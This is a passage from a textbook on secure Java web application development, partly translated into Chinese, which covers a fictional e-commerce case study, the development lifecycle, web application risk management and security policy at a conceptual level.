a Need-to-know is a concept where information is only provided for individuals or roles based on their need to know (or access) that information. This is also known as the concept of least-privilege, which is defined as the feature of a system in which operations are granted the least permission possible to perform their tasks.

b HTTPS or hypertext transfer protocol secure is an encrypted HTTP link that is facilitated by a server-side secure sockets layer (SSL) or transport layer security (TLS) certificate.

### 4.3 应用程序开发流程概述

After careful consideration, involving several discussions with several software application vendors and application development organizations, Panthera's management has decided to contract with Jaguar InfoSolutions for developing the custom e-commerce application as per Panthera's requirements. Jaguar InfoSolutions has developed several applications for banking and insurance companies as well as some other e-commerce companies. They are aware of security compliance requirements and have demonstrated their aptitude with Web application security design and implementation. After a joint discussion with Panthera's management, including the CTO and CISO, Jaguar has prepared a project plan for the development of Panthera's envisaged e-commerce application.

#### 4.3.1 应用程序开发流程

The application development process for Panthera's new e-commerce application has been developed after a great deal of thought concerning the entire process. Jaguar's application team dedicated to the project was involved in detailed discussions with Panthera's management and the committee created to spearhead the e-commerce development project. The application development process has been created as follows:

- Detailed application requirements
- Application design
- Application development
- White- and black-box testing
- User acceptance testing
- Deployment

##### 4.3.1.1 详细的应用程序需求

The requirement-gathering phase is an extremely important phase in application development. The application development life cycle is made very clear and much more efficient with a clear set of requirements. The first step in the development of Panthera's Web application is the formulation of detailed functional and nonfunctional requirements. We are quite familiar with the functional requirements for an e-commerce application and shall focus on the security requirements in this book. Jaguar has decided to adopt the process of risk management to ensure that security is built into the application from its inception and carried through its deployment. Among the processes of risk management, the first is risk assessment, where a detailed process of understanding critical application data, threat modeling, and risk mitigation steps provides a set of detailed security requirements that are to be included in the Web application.

##### 4.3.1.2 应用程序设计

Once detailed requirements are formulated for the Web application, it is natural that these requirements be given some shape. This is the design phase of the application development life cycle. The Web application design is created for all functional and nonfunctional aspects of the application, with the help of flowcharts and use cases. As security requirements will be included in the detailed requirements, and as they are an important consideration for the new application for Panthera, security use cases and diagrams must be created to develop the design for the security functionality and capability, which is part of Panthera's new e-commerce application.

##### 4.3.1.3 应用程序开发

Application development is the phase of the application development life cycle during which the Web application is actually coded. Coding is a comprehensive process, where the application is developed by developers from scratch and actually brought to life. Section 3 of this book provides a detailed insight into the secure coding requirements for a Java Web application, as well as some insights into code for logging, key management, encryption, and access control.

##### 4.3.1.4 白盒和黑盒测试

Once the application has been developed, it is imperative that it be tested and reviewed before deploying it in a live environment, also popularly known as production environment. Web applications are complex entities that are subject to several bugs and coding flaws, which would have crept into the application during development. The aim of black-box and white-box testing is to ensure that all the functional defects in the application and the coding flaws perpetrated by developers during application development are brought to light and corrected before the application is deployed in the production environment. White-box testing considers the Web application to be a white box. White-box testing is carried out to ensure that the code implementation in the application follows the intended design, to provide evidence of the correct implementation of the designed security functionality of the application. This process is also popularly known as code review. Individuals who are not the code authors ideally perform code reviews, as this ensures objectivity and an unbiased opinion to be rendered on the code written by the developers. Code reviews usually check the code for incorrect coding practices, like the use of System.out.println statements in Java programs, which are used to test and write the output to the local console. Another example of a bad coding practice is to not handle exceptions specifically or by not handling exceptions with the use of a try-catch statement. Security should also be one of the important considerations for a code review process. Nonsecure coding practices are one of the prime causes of festering vulnerabilities in Web applications. Code reviewers should ensure that nonsecure coding practices, like unvalidated input and wrong implementation of cryptography, are checked during the code review process. Organizations, in the case of high-risk Web applications like online banking, e-commerce, or online share-trading applications, insist on a code



由专业第三方进行的审查流程，以确保编码实践的安全性、质量和一致性，这体现在强大的应用程序中。

Web应用程序测试的另一个方面是黑盒测试。在此过程中，Web应用程序被视为黑盒，不审查代码。对应用程序的功能、可扩展性、性能以及最近的安全性进行测试。建议聘请独立的应用程序测试团队来测试Web应用程序。应用程序中的功能缺陷——例如计算错误、应用程序中的有缺陷的按钮或界面，以及由于不同浏览器平台上的渲染不正确而导致的应用程序缺陷——在黑盒测试过程中进行测试。黑盒测试还涉及压力测试过程，其中应用程序加载大量数据以检查其性能和一致性。黑盒测试也有安全性方面，因为Web应用程序安全性已成为相当重要的考虑因素。漏洞评估和渗透测试是Web应用程序的两种流行黑盒测试技术。漏洞评估是一项旨在发现Web应用程序及其环境中固有的所有漏洞的练习。漏洞评估的交付成果是一份报告，详细说明在Web应用程序及其环境中发现的所有漏洞，并根据其严重性对其进行分类。漏洞评估练习是手动和自动化测试技术的结合，其中自动化测试是使用当今市场上可用的大量Web应用程序漏洞评估工具进行的。渗透测试是漏洞评估的延伸，其中渗透测试人员模拟Web应用程序攻击。渗透测试人员（或称渗透测试员）对相关Web应用程序进行画像，了解其漏洞作为漏洞评估练习的一部分，随后尝试利用这些漏洞以获取对应用程序或其环境的控制权。例如，Web应用程序中的SQL注入漏洞可能导致攻击者能够完全控制数据库服务器。渗透测试旨在为Web应用程序漏洞提供名副其实的概念验证，以突出其严重性，并为开发人员和架构师提供关于其可能且最有效的修复方法的见解。本书第4节将深入介绍测试Java Web应用程序安全性的过程。

##### 4.3.1.5 用户验收测试

用户验收测试，通常称为UAT，是应用程序部署到生产环境之前由最终用户进行的最后测试阶段。这种测试旨在让最终用户和其他相关利益相关者相信，部署到其环境中的应用程序满足其要求。UAT仅在单元、系统和集成测试等所有其他类型的测试执行完成后进行。在应用程序接受UAT之前，技术缺陷和故障应已修复。UAT将基于应用程序在现实世界中的功能开发的多个用例，模拟应用程序的实际使用。一旦最终用户根据所有测试用例对应用程序进行了全面测试，他们就会对应用程序签字确认，接受该应用程序满足最终用户的所有要求。

##### 4.3.1.6 部署

部署是应用程序开发生命周期中的重要步骤。这是Web应用程序准备部署到实时环境或生产环境，并实际投入预定用途的时候。Web应用程序的部署，如同应用程序开发生命周期中的其他一切，需要一套有条不紊的流程和程序，以确保Web应用程序能够一致且按预期工作。部署通常涉及设置环境，包括Web/应用程序服务器、数据库服务器以及相应的网络基础设施。安全性是部署过程中的重要考虑因素，因为由于部署不正确或不存在，多个漏洞往往会渗入原本健壮的Web应用程序中。例如，在部署托管在Apache Tomcat服务器上的应用程序时，如果管理员未更改服务器的默认凭据，攻击者可能能够访问服务器，使用默认凭据，并完全控制Web服务器，导致应用程序被攻破。部署过程中的安全性通常涉及更改供应商提供的默认凭据、修补操作系统/应用程序服务器/Web服务器/数据库平台、为Web应用程序设置和配置SSL/TLS以进行加密传输，以及设置安全网络连接等。

### 4.4 总结

本章重点介绍了将作为本书后续基础的案例研究。本章深入探讨了一个假设的零售组织及其对新的安全电子商务解决方案的需求。本章讨论了零售商在当前电子商务应用程序及其多个安全缺陷方面面临的问题，使其面临互联网攻击，并不符合安全合规性要求。它还讨论了像Panthera这样的零售组织对安全性的需求和重要性，并深入探讨了电子商务应用程序必要变更背后的一些因素。

## 安全 Java Web 应用程序的基础

## 第 5 章

## Web应用程序安全风险洞察

本章将重点介绍构建安全Web应用程序的基础。任何安全实现的基础都基于对风险的理解。我们将重新审视构成风险要素的一些关键概念，并更深入地了解特定于Web应用程序的威胁、漏洞和控制措施。本章还旨在介绍安全合规性的重要方面及其对Web应用程序安全性的影响。风险评估的实践及其在构建安全Web应用程序中的重要性将在本章中详细阐述。

### 5.1 Web应用程序安全风险管理的必要性

我们在第2章中探讨了风险的重要性。正如我们已经讨论过的，风险是威胁利用特定漏洞的影响及其发生概率。同样，安全始终基于风险，毫无例外。如果没有风险，就不需要安全，安全的想法也永远不会产生。因此，理解风险是构建安全计划最重要的方面之一。例如，一个组织认为其最重要的资产是客户列表，该列表以电子表格形式存在。如果该组织不费心去了解信息（即客户列表）面临的威胁以及可能导致客户列表被窃取、篡改或破坏的漏洞，那么该组织将不知道从哪里开始制定客户列表的保护策略。由于他们完全不了解威胁、漏洞、威胁利用特定漏洞的影响以及发生的概率，他们将无法为客户信息实施正确的保护策略，或者根本无法实施。因此，风险管理成为Web应用程序安全性的重要方面。

#### 5.1.1 风险管理

风险管理是一个涉及三个子流程的过程：

- 风险评估
- 风险缓解
- 持续评估

##### 5.1.1.1 风险评估

风险评估是识别风险并评估其影响的过程。风险识别是风险评估的首要步骤。在风险识别过程中，需要识别关键信息资产、威胁、漏洞和影响。风险评估涉及资产识别、威胁画像和漏洞评估等过程。它是风险管理流程的第一步。

##### 5.1.1.2 风险缓解

风险缓解是风险管理中的下一个过程。它涵盖了在风险评估阶段已识别和评估的某些风险降低措施的优先级排序、实施和持续维护。风险缓解过程主要侧重于根据风险的影响和概率对风险进行优先级排序，并制定控制措施，以确保风险得到缓解或至少降低。

##### 5.1.1.3 持续评估

一旦风险已评估且缓解计划已实施，就必须对特定控制措施或一组控制措施进行持续评估，以确保其效率和有效性。成功的风险管理计划的最终阶段在此阶段形成闭环，即控制措施（风险降低保障）随时间持续评估，而威胁和漏洞可能不断变化，然后风险评估的循环再次发挥作用。

威胁、漏洞及其影响会随着时间推移、技术进步、当前环境变化或企业业务需求变化而不断演变和改变。例如，如果向组织现有应用程序添加新模块，则需要进行风险管理以了解变更对当前应用程序的影响。必须重复一系列类似的风险管理流程，以确保源自新模块或变更环境的任何额外风险得到充分应对。不幸的是，风险是一个常被大多数组织忽视的概念。大多数人倾向于过度关注控制措施，这往往会自食其果。控制措施源自已识别、评估和优先排序的风险。如果一个人不了解风险，控制措施可能毫无用处或用处不大。这会降低有效性和效率，并给组织和个人带来虚假的安全感，他们错误地认为已实施的控制措施是功能正常且有效的。Web应用程序也不例外。当今的Web应用程序在组织关键信息资产的存储、处理或传输中发挥着不可或缺的作用。另一方面，Web应用程序也正在被


![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_99_0.png)

图 5.1 风险管理的循环。

攻击者以此为目标窃取相同的信息资产，这就是为什么 Web 应用程序的风险管理变得至关重要，因为安全是 Web 应用程序开发不可或缺的方面。图 5.1 代表了 Web 应用程序风险管理的流程。

#### 5.1.2 Web 应用程序风险管理的益处

为 Web 应用程序执行有效且完整的风险管理流程有多项益处：

- 安全功能清晰度
- 软件开发生命周期
- 合规性
- 成本节约
- 安全意识
- 全面的安全测试

##### 5.1.2.1 安全功能清晰度

清晰度或许是风险管理活动最大的益处。有效的风险管理流程侧重于这样一个事实：所有风险都需要首先被识别。威胁和漏洞会被画像并识别，随后对这些威胁和漏洞的影响和概率进行评估。一旦风险评估完成，风险将根据严重性和紧迫性进行优先级排序，并借助安全控制措施制定和评估缓解策略，以应对已识别的风险。结构化的风险管理流程为安全功能的实施提供了大量清晰度，是健全安全计划或架构的基础。就 Web 应用程序而言，在应用程序开发生命周期开始阶段执行的风险管理计划为应用程序利益相关者和架构师提供了大量清晰度。有效的风险管理计划确保安全要求被考虑并从一开始就构建到应用程序中。对于所有相关人员——架构师、开发人员、应用程序支持人员和其他利益相关者——都清楚保护 Web 应用程序免受组织内外普遍存在的众多威胁所需的安全要求类型和范围，因此存在大量清晰度。

风险管理利用组织对业务流程或关键信息资产的知识，提供可能在应用程序中出现的风险的全面视图。例如，电子商务商家会有非常了解电子商务业务的个人，他们会为其关键信息资产可能存在的威胁和漏洞提供全面的洞察。让我们探讨一下风险管理如何提高应用程序开发生命周期中不同利益相关者对保护策略的清晰度：

- 管理层/应用程序所有者必须清楚应用程序的威胁以及可能部署的保护策略，这一点非常重要。管理层/应用程序所有者是应用程序开发的关键推动者，也是其最大的受益者。当应用程序影响组织的财务、声誉或运营福祉时，该应用程序对管理层来说就变得至关重要。风险管理流程旨在对可能在应用程序中出现的众多威胁和漏洞投下急需的光芒，如果被攻破，这些威胁和漏洞会对组织的财务、声誉或运营效率产生深远的不利影响。例如，如果电子商务应用程序被攻破，这不仅会影响电子商务商家的财务福祉，还会影响组织的声誉和运营效率。当商家/应用程序所有者意识到这一事实并对前路清晰时，安全作为应用程序开发生命周期的一部分，将朝着正确的方向获得欢迎的推动力。

- 关于软件开发有一句很好的引语，在探讨风险管理如何为开发人员和应用程序架构师提供清晰度时似乎很合适：*‘在水面上行走，并根据规格开发软件，如果两者都冻结，则都很容易。’* 有些人会说，做到这一点是乌托邦式的。应用程序的规格在实际开发之前很少被冻结。安全在这种情况下是最大的受害者之一，因为组织通常不会在一开始就考虑安全要求。当意识到安全需求时，应用程序通常已处于开发的高级阶段，将安全措施补救到应用程序中是笨拙而尴尬的。在某些情况下，这种场景会对应用程序造成更大的损害。特别是架构师和 Web 应用程序的开发人员将从风险管理流程中获益匪浅，因为在 Web 应用程序开发生命周期开始时，对风险识别和要构建到应用程序中的保护策略给予了高度重视。有效的风险评估将确保提供给开发人员的安全要求是一套全面的要求，这些要求将从一开始就构建到应用程序中。

- 测试是应用程序开发生命周期不可或缺的一部分。虽然功能测试和压力测试在任何应用程序开发中都很常见，但安全测试最近在 Web 应用程序开发生命周期中占据了非常重要的地位。Web 应用程序安全测试是一门专门的科学，要求测试专业人员利用手动和自动化方法来检查常见的 Web 应用程序漏洞。测试的清晰度得到了极大的实现，因为测试规格很大程度上取决于对威胁的理解以及这些威胁将如何利用各种应用程序漏洞。在风险评估阶段，威胁画像活动极其有益，不仅对应用程序的设计和开发有益，也对测试人员设计和开发全面的安全测试用例有益。

* 这句著名的编程引语是 Edward V. Berard 的创作。可在 http://turlcrisip.hu/perma/448371362 查阅。

##### 5.1.2.2 软件开发生命周期

当今安全 Web 应用程序最重要的要求是安全性从一开始就构建到应用程序中。大多数软件开发生命周期（SDLC）流程的主要问题之一是，在应用程序设计和开发的核心阶段，对 Web 应用程序安全方面的关注不足。将安全性构建到已开发的应用程序中会变成一个昂贵且繁琐的过程。SDLC 流程通常从需求收集开始，从中创建应用程序设计。一旦应用程序设计被创建并最终确定，开发过程便开始，随后是应用程序的测试、部署和维护。通过将风险管理流程映射到软件开发生命周期，急需的安全性方面被纳入应用程序开发流程中，从一开始就如此。在第 6 章中，我们将探讨将风险管理流程映射到应用程序开发生命周期。图 5.2 说明了风险管理如何与 SDLC 流程映射。

##### 5.1.2.3 合规性

如前所述，安全合规性已成为当今全球组织的重要考虑因素。萨班斯-奥克斯利法案（SOX）、健康保险可携性和责任法案（HIPAA）以及支付卡行业数据安全标准（PCI-DSS）等安全标准和合规要求在现代世界中的作用是强制性的。风险管理是大多数安全合规标准或框架的基本要求之一。HIPAA 规定，医疗保健行业必须使用结构化风险评估方法进行风险评估。PCI-DSS 是面向处理持卡人数据的商户、信用卡处理商和服务提供商的标准，其要求 6.3 指出，应用程序的软件开发生命周期文档需要考虑日志记录、身份验证和授权等安全要求。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_101_0.png)

图 5.2 风险管理流程与应用程序开发生命周期的映射。




##### 5.1.2.4 成本节约

成本节约是在经济困难时期需要考虑的重要因素。组织因缺乏适当的安全功能而损失数百万美元，因此在生产环境中使用是不可接受的。这迫使应用程序陷入无休止的开发周期和努力中。这种情况发生在组织从应用程序创立之初就没有规划和设计安全功能时。客户坚持将安全功能纳入应用程序。对安全功能的这一要求在开发生命周期的后期阶段出现，或因为客户要求而导致应用程序开发生命周期混乱，造成延误和收入损失。

成本节约的另一个例子性质更为恶劣，即组织的 Web 应用程序被黑客攻击且数据被窃取。他们将被迫实施安全控制，但声誉损失和可能的罚款成本更高，从长远来看可能无法弥补。组织在不安全的应用程序方面还会遇到合规性问题。在当前场景中，部署应用程序的客户非常关注应用程序安全。他们会确保将资金花在本质上安全、符合某些安全标准和指南或经过安全评估并被认定为安全的解决方案上。组织通常发现其开发的应用程序在这些安全功能方面有所欠缺，因此其应用程序最终输给了更安全的应用程序。因此，即使仅从机会成本角度来看，构建安全应用程序始终是明智之举。

##### 5.1.2.5 安全意识

有效的风险管理计划确保与应用程序及其开发相关的所有利益相关者都参与风险管理过程。这确保了管理层、架构师、开发人员、测试人员、集成人员和其他利益相关者了解可能导致严重财务和声誉损失的威胁。安全意识在这方面是一种强大的动力。意识是在组织中建立安全文化的基本且最重要的方面之一。如果个人不了解威胁、漏洞和利用的可能后果，任何安全计划的有效性都将受到严重影响，因为本质上需要人员来确保安全得到实施和遵守。

管理层是 Web 应用程序开发和部署的主要利益相关者之一，应了解安全问题。当 Web 应用程序可能产生财务影响时，这一点尤为重要。当管理层了解 Web 应用程序安全问题及其后果时，他们将被敦促关注保护这些应用程序，其政策和指令将渗透到组织的其他部分。如果管理层了解多种多样的 Web 应用程序安全威胁及其可能影响，预算和商业案例考虑将大有帮助。当管理层不了解安全风险时，可能成为安全投资的最大反对者。预算问题今天是现实，管理层希望确保每一分钱都花在适当的需求上。这常常迫使管理层在安全支出和投资上做出近视的决策。这通常发生在他们不了解安全漏洞后果时。有效的、更重要的是包容性的风险管理计划确保管理层的意识和知识得到充分利用，以确保为 Web 应用程序制定的保护策略得以实现。

应用程序架构师和开发人员是应用程序开发系统的组成部分。他们的努力最终转化为 Web 应用程序。他们需要了解影响 Web 应用程序的安全问题，以便超出常规功能需求领域，从应用程序创立之初就将安全构建到 Web 应用程序中。业界普遍承认，开发人员在很大程度上不了解（或不熟悉）Web 应用程序的保护策略和防止 Web 应用程序攻击的安全编码实践。架构师和开发人员的这一疏忽在代码审查或测试阶段未被发现和纠正。缺乏意识还会导致代码审查过程或测试过程未注意到可能因不当编码实践而进入应用程序的漏洞。根据 Gartner 的调查，Web 应用程序中近 75% 的安全漏洞是软件缺陷的结果。风险管理通过安全意识在很大程度上有助于培育安全文化。

##### 5.1.2.6 促进安全测试

Web 应用程序会针对性能和数据处理能力进行测试，但 Web 应用程序的安全测试常常被忽视。鉴于当前 Web 应用程序攻击频发，任何希望保护其 Web 应用程序及其数据的组织都有必要对其 Web 应用程序进行安全测试。Web 应用程序的安全测试涉及执行测试以验证底层基础设施组件（如 Web/应用程序服务器和数据库平台）的安全性，针对缓冲区溢出条件或代码执行漏洞等常见漏洞。除了测试这些基础设施组件外，还需要对托管在 Web/应用程序服务器和数据库服务器上的 Web 应用程序进行测试。有效的 Web 应用程序安全测试采用自动和手动方法相结合的方式，对应用程序进行多种常见 Web 应用程序漏洞测试，范围从跨站点脚本、身份验证漏洞和不安全的加密存储到 SQL 注入。风险管理自然倾向于促进全面测试，以确保设计和开发期间识别的所有风险都已修复，并识别并暴露任何剩余风险。风险评估是风险管理过程的第一步，重要的是要了解，风险评估的关键要素之一是理解、剖析和建模威胁及其向量。威胁剖析和建模不仅为管理层、开发人员和架构师提供了关于各种威胁和针对 Web 应用程序的可能攻击的巨大清晰度，还涉及需要部署的保护策略以防范已识别的威胁和向量，同时也大大有利于测试人员针对 Web 应用程序安全进行全面测试。威胁模型和剖析可供测试人员用于设计和部署攻击向量和有效载荷，这些可用于测试应用程序的 Web 应用程序漏洞。威胁建模和剖析还促进测试团队创建滥用用例。滥用用例本质上是 Web 应用程序攻击的用例。它们旨在模拟对应用程序的攻击。

#### 5.1.3 风险评估阶段概述

风险评估是风险管理周期的第一个过程。风险评估是根据威胁、漏洞以及威胁利用这些漏洞的影响来识别、评估和评价风险的过程。虽然有几种评估企业或组织风险的标准和方法论，但没有针对 Web 应用程序风险的特定方法论。本章的目的是介绍一种评估 Web 应用程序风险的结构化方法论，借鉴几种结构化风险评估方法论（如 OCTAVE（关键运营威胁、资产和漏洞评估）、NIST SP800-30（一种在软件开发生命周期期间对系统进行风险评估的方法论）以及用于威胁建模 Web 应用程序安全攻击的 DREAD 方法论）中的一些最佳概念。Web 应用程序安全风险评估的简要概述如下：

- 系统特征描述
- 威胁剖析和威胁建模
- 风险缓解策略—为 Web 应用程序制定详细的安全需求

风险评估阶段的过程在图 5.3 中突出显示。

* 有关 Gartner 研究的详细信息可在此处找到：https://www.cenzic.com/resources/reg-required/videos/Gartner-on-Web-Application-Security/.

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_104_0.png)

### 图 5.3 Web 应用程序风险评估概述。

### 5.2 系统特征描述过程—风险评估

#### 5.2.1 系统特征描述过程概述

Web 应用程序风险评估的第一步是对正在设计和开发的系统进行特征描述。系统特征描述过程包括识别需要保护的关键信息资产的子过程。关键信息资产是那些没有



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_105_0.png)

## 图 5.4 系统表征阶段及其子流程。

应用程序将受到不利影响。这些信息资产对组织至关重要，并通过 Web 应用程序进行存储、处理或传输。识别关键应用程序数据/信息资产是当务之急，因为它将是后来为保护应用程序数据而制定的控制措施和风险缓解计划的唯一决定因素。理由很简单：我们如何知道保护什么以及保护多少？答案显然在于识别关键资产，并了解其机密性/完整性/可用性被泄露的影响。系统表征的另一个方面是考虑应用程序的各种用户及其对关键信息资产的访问。这能大大明确用户类型及其与关键信息资产的交互方式。例如，面向普通公众的 Web 应用程序比仅面向组织员工的应用程序风险更大。最后，系统表征涉及了解基本应用程序架构及其部署环境。网络图用于了解应用程序的部署环境。应用程序架构图用于了解应用程序的系统接口以及应用程序交互的系统，以制定与每个接口建立的信任级别。图 5.4 说明了构成系统表征过程的子流程列表。

#### 5.2.2 识别关键信息资产

在当今世界，一个组织是一个巨大的信息仓库。财务信息、营销信息、生产信息和客户信息是其中几种信息类型。1987 年电影《华尔街》中的一句名言耐人寻味。该电影讲述的是股市及其参与者。主角戈登·盖柯说：“据我所知，最有价值的商品就是信息。”毫无疑问，信息是任何组织的命脉。然而，关键信息构成了所有其他信息中最有价值的部分，需要被视为资产。对于银行客户来说，账户信息、客户记录等将是极其宝贵的信息。没有信息，银行将无法运作。对于一家建筑事务所，其建筑设计可能是其最关键的信息。这些资产对该实体极其宝贵。没有建筑设计，该事务所将无法开展业务。同样，每个组织都希望拥有对其业务至关重要的一组信息资产，并且组织希望确保其业务不会因资产机密性、完整性或可用性的丢失（取决于其敏感性）而受到阻碍。一个国家的国防深度依赖于其关键国防机密，任何此类信息的机密性泄露都可能导致国家安全的重大损失。供应商向潜在客户报价是一项关键信息资产，对该信息的任何修改（完整性泄露）都可能导致供应商遭受重大收入损失。对于电子商务商家来说，Web 应用程序（通过其进行的交易信息）是一项关键资产，如果网站长时间不可用，此类组织将遭受严重的收入损失。

作为安全风险评估练习的一部分，识别关键信息资产始终很重要。就 Web 应用程序而言，关键信息资产是指通过 Web 应用程序存储、处理或传输的信息资产。不同的信息资产在 CIA 三要素中有不同的安全要求。例如，在涉及国防机密的情况下，机密性是需要维护的最重要属性。虽然可用性和完整性也可能是次要考虑因素，但机密性是主要关注的属性。在涉及股票报价等财务信息的情况下，完整性将是最重要的属性，因为股票报价数字的微小变化在某些情况下会导致数百万美元的损失或收益。

识别关键信息资产是风险评估活动中最重要的阶段之一，因为资产识别有缺陷会导致风险评估活动被错误应用，或导致该活动失效。几次风险评估之所以偏离方向，是因为信息资产识别和评估有误。如果要对 3000 台服务器进行漏洞扫描活动，而其中只有 500 台服务器包含关键资产，那么该活动将是浪费且无效的，组织将不必要地花费宝贵的时间和资源来缓解那 2500 台不需要该级别保护的服务器上的漏洞。话虽如此，也应注意，并非所有风险都可以缓解。对关键信息资产的关注为控制措施的实施提供了明确的范围，在此基础上可以制定保护策略。在多种情况下，关键资产与其他可能是非关键的元素紧密相关。组织在保护关键资产的过程中，可能会不知不觉地为这些元素也增加一层安全性。虽然保护的焦点是关键信息资产，但它通常也能确保非关键信息元素的安全。

##### 5.2.2.1 制定关键信息资产列表

在风险评估阶段的第一阶段，识别关键信息资产并根据其对组织的重要性进行评估是重要的活动。在此阶段适当地识别信息资产非常重要，否则整个风险评估将变得无效且误导。让我们探讨一下如何创建由 Web 应用程序存储、处理或传输的信息资产汇总集：

- 研讨会
- 问卷
- 描述表

研讨会：研讨会是创建信息资产汇总列表的最有效方式。OCTAVE 方法论规定，需要开展高层管理、运营管理和员工研讨会，以深入了解组织的关键资产。虽然 OCTAVE 是一种企业风险评估方法论，但其原则也可应用于 Web 应用程序。在制定应用程序需求之前，需要与管理层/客户讨论将存储、处理或传输的关键信息类型。配合头脑风暴会议的研讨会将确保在与管理层/客户的互动过程中揭示最全面的关键资产视图。研讨会利用组织现有的知识。利用少数关键人员的知识，可以充分挖掘组织经验并实现信息资产的全面视图。

问卷：问卷是获取关键信息资产信息的有效媒介。在多种情况下，个人分布于不同国家的不同地点，此时研讨会可能不可行。问卷包含旨在获取确定 Web 应用程序存储、处理或传输的关键资产类型所需信息的问题。根据问卷结果，风险评估团队汇总信息，并准备需要进行风险评估的关键信息资产列表。

描述表：描述表与问卷类似，但细节程度不同。这种技术通常效果最差，因为它要求受访者在表格中记录大量细节，而大多数人由于时间限制或缺乏动力并不这样做。个人很少花时间填写关键信息资产的适当描述，这种分析的最终结果通常模糊且徒劳。这更适合较小的实体，因为需要分析的结果不会太多。

#### 5.2.3 用户角色与关键信息资产访问

用户画像是了解预期应用程序的一项非常重要的活动。一旦应用程序的关键信息资产已列出，拼图的下一部分就是了解可能作为应用程序一部分存在的用户类型，以及这些用户对这些关键信息资产的访问级别。Web 应用程序的用户可以根据情况创建、更新或删除关键应用程序数据。风险评估必须捕捉谁有权访问所述关键信息资产，以及个人拥有何种访问权限。例如，电子商务应用程序的客户将有权访问其账户信息，包括个人详细信息、交易历史记录、订单状态以及应用程序存储、处理或传输的信用卡信息。

同样，电子商务应用程序的管理员将有权访问 Web 应用程序中的库存相关信息。管理员可以插入、更新和删除库存相关信息，如库存项目名称、价格和折扣。

为用户画像并捕获其可访问的信息资产信息的理想方式是配置访问控制矩阵。访问控制矩阵描述了每个个体（主体）对关键信息资产（客体）的权限。在典型的操作系统中，访问控制矩阵将包含特定用户或用户角色是否可以读取、写入或执行系统中特定文件的信息。





#### 5.2.4 理解基本应用架构

理解应用程序的架构是系统特征描述阶段的重要步骤。不同系统之间的接口在 Web 应用程序中通常很常见。任何 Web 应用程序作为外部接口，都具有连接到数据库或文件服务器的功能。在某些情况下，Web 应用程序还会与其他企业应用程序（如电子邮件和消息传递应用程序）进行交互。在将安全性纳入 Web 应用程序时，需要创建 Web 应用程序及其子系统和接口的简单部署图。随着安全功能和能力的制定，与安全实现相关的特定细节（如身份验证和授权、加密以及日志记录）需要纳入应用程序部署架构中。

出于风险评估目的，基本应用架构图中捕获的信息如下：

- 部署拓扑
- 系统接口

##### 5.2.4.1 部署拓扑

风险评估在了解应用程序将要部署的网络拓扑后会更加有效。网络图对于了解应用程序将要部署的逻辑环境最为有效。应创建网络图，以包含服务器、网络组件以及作为网络一部分存在的逻辑段的布局。需要突出显示网络内外的网络连接，以便对连接到 Internet 或内联网的连接提供足够的清晰度。了解组织实施的网络安全控制措施，在为 Web 应用程序制定安全要求时也将大有帮助。在部署过程中，还可以考虑防火墙配置和路由器配置。例如，如果组织的边界防火墙明确禁止在某个特定端口上的网络流量，因为其处于不安全状态，那么应用程序架构师可能能够通过开发在不同端口上工作的应用程序，来避免不必要的配置时间和可能的漏洞。

##### 5.2.4.2 系统接口

Web 应用程序作为其运行环境的一部分，会与其他系统或服务进行交互。Web 应用程序最常与数据库进行接口交互，用于数据的插入、更新和删除。除了数据库，当今的 Web 应用程序还广泛与电子邮件和消息传递应用程序进行交互，用于发送和接收消息，这些消息可能构成 Web 应用程序的输出或输入。就电子商务 Web 应用程序而言，Web 应用程序的关键接口之一是与支付网关的接口，Web 应用程序通过该接口发送信用卡或银行信息以进行授权，并接收有关交易批准/拒绝状态的信息。Web 应用程序还通常与文件服务器进行交互，以进行基于文件的操作，例如促进文件下载和将文件写入上述服务器。Web 应用程序最常见的接口是用户通过浏览器访问应用程序的接口。此接口通常是 Web 应用程序中最公开的接口。理解系统接口对于风险评估至关重要，因为应用程序的关键信息资产交换是通过这些接口进行的。我们的重点是了解应用程序中的信息流，这可以通过研究接口之间的数据交换来实现。了解这些接口之间的信息交换，可以用于深入了解可以对通过这些接口交换的数据所具有的信任级别。基于信任级别，可能需要牢记风险，随后为其创建安全功能。例如，Web 应用程序的一个接口是用户界面，必须牢记用户可能是合法用户，也可能是恶意用户。牢记用户可能是恶意的，用户输入的数据的信任级别自然较低，安全功能可以在考虑用户界面交换数据的低信任级别的情况下制定。为这些接口元素之间的交互设计的安全功能，可以在考虑正在传输的数据的关键性以及可以预期来自这些接口系统或正在传输到这些接口系统的数据的信任级别的情况下进行设计。

### 5.3 为 Web 应用程序制定安全策略

#### 5.3.1 Web 应用程序安全策略概览

Web 应用程序的安全策略就像整个组织的管理指令。它们对于在应用程序中定义基本安全功能起着关键作用，并构成了安全 Web 应用程序的基础。应用程序所有者、管理层和客户在制定 Web 应用程序的安全相关期望方面起着关键作用。当业务领导利益相关者与应用程序架构师和开发人员协作，识别并制定安全目标时，此练习效果最佳。安全策略是基于某些关键参数制定的，这些参数可用作为 Web 应用程序实施的安全控制措施的基准。其中一些如下所示：

- 财务风险和影响
- 法规和合规性
- 合同义务
- 声誉和组织信誉

##### 5.3.1.1 财务风险和影响

财务风险和影响是 Web 应用程序的关键政策考量因素。财务损失风险对安全策略以及随后 Web 应用程序的安全功能有重大影响。理想情况下，财务损失风险应与为处理敏感信息的 Web 应用程序提供的安全级别成正比。例如，与互联网银行 Web 应用程序相比，软件开发论坛类型的 Web 应用程序财务损失风险较低。如果互联网银行应用程序被攻破，那么可能发生的财务损失可能需要为 Web 应用程序实施更高级别的安全控制措施。根据应用程序，明确了解组织的财务后果非常重要。在制定安全策略以及随后为 Web 应用程序制定安全要求时，需要评估数据泄露的财务影响。

##### 5.3.1.2 法规和合规性

法规和合规性要求已成为全球多个组织安全工作的关键驱动因素之一。当今，特别是对于 Web 应用程序，法规安全目标在很大程度上受到 PCI-DSS 或 HIPAA 等合规性要求的推动。法律要求也是制定 Web 应用程序安全目标的主要力量。萨班斯-奥克斯利法案（简称 SOX）要求，用于生产上市公司财务报表的系统周围的内部控制必须能够确保数据不会被篡改。加州安全泄露信息法案要求维护组织在其系统中存储的个人信息的隐私。该法案规定，在发生未加密个人信息泄露的情况下，必须通知每个受影响方。我们将在本章的下一节中讨论不同类型的安全合规性要求及其对应用程序安全的影响。

##### 5.3.1.3 合同义务

